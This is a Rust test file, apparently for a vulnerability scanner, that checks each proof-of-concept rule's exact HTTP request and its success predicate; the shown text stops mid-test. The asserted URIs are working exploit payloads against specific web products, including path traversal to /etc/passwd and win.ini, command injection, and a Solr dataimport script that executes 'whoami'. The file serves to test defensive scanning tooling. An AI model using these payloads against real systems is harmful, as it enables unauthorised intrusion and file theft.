// Generated source-derived callback fixtures. No network or target code execution.
use crate::poc::{self, Phase, Response};

#[test]
fn callback_0358_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(358).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/images/../../../../../../../../etc/passwd"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0518_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(518).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/getcfg.php"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            10, 226, 255, 240, 235, 109, 115, 229, 48, 133, 35, 54, 175, 32, 154, 37, 97, 128, 246,
            94, 188, 15, 185, 210, 147, 71, 176, 149, 169, 9, 31, 172
        ]
    );
    let good = Response {
        code: 200,
        body: r####"password"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0535_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(535).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/cgi-bin/system_mgr.cgi?cmd=cgi_get_log_item&total=;id;"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"uid"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0567_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(567).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(
        requests[0].uri,
        r####"/solr/flow/dataimport?command=full-import&verbose=false&clean=false&commit=false&debug=true&core=tika&name=dataimport&dataConfig=%0A%3CdataConfig%3E%0A%3CdataSource%20name%3D%22streamsrc%22%20type%3D%22ContentStreamDataSource%22%20loggerLevel%3D%22TRACE%22%20%2F%3E%0A%0A%20%20%3Cscript%3E%3C!%5BCDATA%5B%0A%20%20%20%20%20%20%20%20%20%20function%20poc(row)%7B%0A%20var%20bufReader%20%3D%20new%20java.io.BufferedReader(new%20java.io.InputStreamReader(java.lang.Runtime.getRuntime().exec(%22whoami%22).getInputStream()))%3B%0A%0Avar%20result%20%3D%20%5B%5D%3B%0A%0Awhile(true)%20%7B%0Avar%20oneline%20%3D%20bufReader.readLine()%3B%0Aresult.push(%20oneline%20)%3B%0Aif(!oneline)%20break%3B%0A%7D%0A%0Arow.put(%22title%22%2Cresult.join(%22%5Cn%5Cr%22))%3B%0Areturn%20row%3B%0A%0A%7D%0A%0A%5D%5D%3E%3C%2Fscript%3E%0A%0A%3Cdocument%3E%0A%20%20%20%20%3Centity%0A%20%20%20%20%20%20%20%20stream%3D%22true%22%0A%20%20%20%20%20%20%20%20name%3D%22entity1%22%0A%20%20%20%20%20%20%20%20datasource%3D%22streamsrc1%22%0A%20%20%20%20%20%20%20%20processor%3D%22XPathEntityProcessor%22%0A%20%20%20%20%20%20%20%20rootEntity%3D%22true%22%0A%20%20%20%20%20%20%20%20forEach%3D%22%2FRDF%2Fitem%22%0A%20%20%20%20%20%20%20%20transformer%3D%22script%3Apoc%22%3E%0A%20%20%20%20%20%20%20%20%20%20%20%20%20%3Cfield%20column%3D%22title%22%20xpath%3D%22%2FRDF%2Fitem%2Ftitle%22%20%2F%3E%0A%20%20%20%20%3C%2Fentity%3E%0A%3C%2Fdocument%3E%0A%3C%2FdataConfig%3E%0A%20%20%20%20%0A%20%20%20%20%20%20%20%20%20%20%20"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"multipart/form-data; boundary=1966379a3af80fe4102863061a103a3e"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            12, 175, 82, 107, 121, 201, 67, 121, 90, 135, 35, 242, 231, 157, 163, 184, 11, 19, 216,
            244, 251, 7, 241, 46, 21, 32, 241, 70, 127, 238, 91, 195
        ]
    );
    let good = Response {
        code: 200,
        body: r####"system"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0628_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(628).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/lib///....//....//....//....//....//....//....//....//etc//passwd"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root:"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0630_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(630).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(
        requests[0].uri,
        r####"/imc/javax.faces.resource/dynamiccontent.properties.xhtml"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            100, 112, 102, 117, 161, 0, 3, 235, 218, 141, 138, 158, 170, 222, 231, 51, 94, 140, 66,
            169, 183, 79, 43, 189, 124, 34, 7, 122, 8, 161, 159, 224
        ]
    );
    let good = Response {
        code: 200,
        body: r####"Windows"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0635_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(635).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/webui/?g=sys_dia_data_down&file_name=../../../../../etc/passwd"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0633_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(633).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/audit/gui_detail_view.php?token=1&id=%5C&uid=%2Cchr(97))%20or%201:%20print%20chr(121)%2bchr(101)%2bchr(115)%0d%0a%23&login=admin"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"审计管理员"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0642_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(642).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(
        requests[0].uri,
        r####"/cgi-bin/SystemLog.cgi?loadLogContent"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            192, 95, 236, 46, 124, 249, 162, 209, 64, 226, 109, 159, 65, 203, 146, 133, 69, 123,
            226, 54, 35, 101, 21, 158, 171, 20, 36, 65, 193, 183, 229, 215
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0649_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(649).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/Login/Check"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            246, 192, 191, 244, 249, 218, 101, 231, 141, 207, 196, 217, 104, 244, 163, 99, 14, 110,
            231, 21, 181, 88, 180, 75, 228, 137, 51, 183, 123, 136, 168, 18
        ]
    );
    let good = Response {
        code: 200,
        body: r####"ok"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0661_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(661).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(
        requests[0].uri,
        r####"/fileDownload?action=downloadBackupFile"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            48, 12, 118, 226, 132, 84, 96, 146, 33, 23, 123, 88, 119, 190, 118, 62, 182, 160, 105,
            88, 150, 20, 165, 48, 214, 61, 98, 93, 177, 32, 159, 174
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0660_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(660).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/him/api/rest/V1.0/system/log/list?filePath=../"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"absolutePath"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0677_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(677).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/Audio/1/hls/..%5C..%5C..%5C..%5C..%5C..%5CWindows%5Cwin.ini/stream.mp3/"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"extensions"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0688_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(688).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/web.config"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"configuration"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0701_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(701).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/appmonitor/protected/selector/server_file/files?folder=/&suffix="####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"folder"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0720_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(720).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"POST"####);
    assert_eq!(requests[0].uri, r####"/debug.php"####);
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            191, 162, 10, 135, 111, 20, 165, 76, 191, 94, 120, 166, 103, 159, 79, 60, 107, 206, 6,
            65, 209, 212, 205, 42, 240, 45, 170, 22, 122, 152, 123, 197
        ]
    );
    let good = Response {
        code: 200,
        body: r####"uid"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0721_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(721).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/download.php?file=../../../../../etc/passwd"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root:"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0824_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(824).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/client/CloseMsg.aspx?user='&pwd=1"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 500,
        body: r####"C4CA4238A0B923820DCC509A6F75849B"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0846_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(846).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/?g=pki_file_download&filename=../../../../../etc/passwd"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root:"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_status]).unwrap());
}

#[test]
fn callback_0868_preserves_exact_request_and_response_predicate() {
    let rule = poc::rule(868).unwrap();
    assert!(poc::preflight(rule, Phase::Scan).is_empty());
    let requests = poc::plan(rule, Phase::Scan).unwrap();
    assert_eq!(requests.len(), 1);
    assert_eq!(requests[0].method, r####"GET"####);
    assert_eq!(
        requests[0].uri,
        r####"/CFCARD/images/SeleaCamera/%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f../etc/passwd"####
    );
    assert!(!requests[0].follow_redirect);
    let mut actual_headers = requests[0].headers.clone();
    actual_headers.sort();
    assert_eq!(
        actual_headers,
        vec![(
            r####"Content-type"####.to_string(),
            r####"application/x-www-form-urlencoded"####.to_string()
        )]
    );
    assert_eq!(
        crate::digest::sha256(requests[0].data.as_bytes()),
        [
            227, 176, 196, 66, 152, 252, 28, 20, 154, 251, 244, 200, 153, 111, 185, 36, 39, 174,
            65, 228, 100, 155, 147, 76, 164, 149, 153, 27, 120, 82, 184, 85
        ]
    );
    let good = Response {
        code: 200,
        body: r####"root:"####.into(),
        head: String::new(),
    };
    assert!(poc::evaluate(rule, Phase::Scan, std::slice::from_ref(&good)).unwrap());
    let bad_body = Response {
        body: "unrelated controlled fixture".into(),
        ..good.clone()
    };
    assert!(!poc::evaluate(rule, Phase::Scan, &[bad_body]).unwrap());
    let bad_status = Response { code: 404, ..good };
